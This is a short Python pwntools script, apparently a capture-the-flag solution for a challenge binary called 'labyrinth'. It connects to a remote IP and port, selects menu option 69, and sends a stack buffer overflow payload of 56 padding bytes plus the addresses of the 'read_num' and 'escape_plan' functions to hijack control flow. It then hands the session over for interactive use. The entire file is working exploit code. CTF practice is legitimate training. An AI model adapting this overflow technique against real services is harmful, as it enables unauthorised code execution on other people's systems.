from pwn import *

context.log_level = "info"

p = remote("154.57.164.66", 32207)
e = ELF("challenge/labyrinth")

payload = b"A" * 56
payload += p64(e.symbols["read_num"])
payload += p64(e.symbols["escape_plan"])
p.sendlineafter(b">> ", b"69")
p.sendlineafter(b">> ",  payload)

p.interactive()